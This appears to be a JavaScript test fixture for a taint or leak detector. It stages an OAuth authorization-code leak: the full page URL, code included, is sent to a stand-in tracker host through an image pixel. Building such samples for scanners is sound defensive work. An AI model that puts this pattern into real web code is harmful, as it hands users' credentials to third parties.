// Taint fixture 16: Referer leak — LEAK (referer-leak, PARTIALLY_RESOLVED).
// The credential-bearing URL is placed in a third-party subresource URL
// (analytics pixel); the analyst must confirm the host is untrusted.
// RFC 9700 §4.2, Rockstar #787160.
const params = new URLSearchParams(window.location.search);
const code = params.get('code');
const img = new Image();
img.src = 'https://tracker.example/pixel?u=' + encodeURIComponent(window.location.href);
void code;
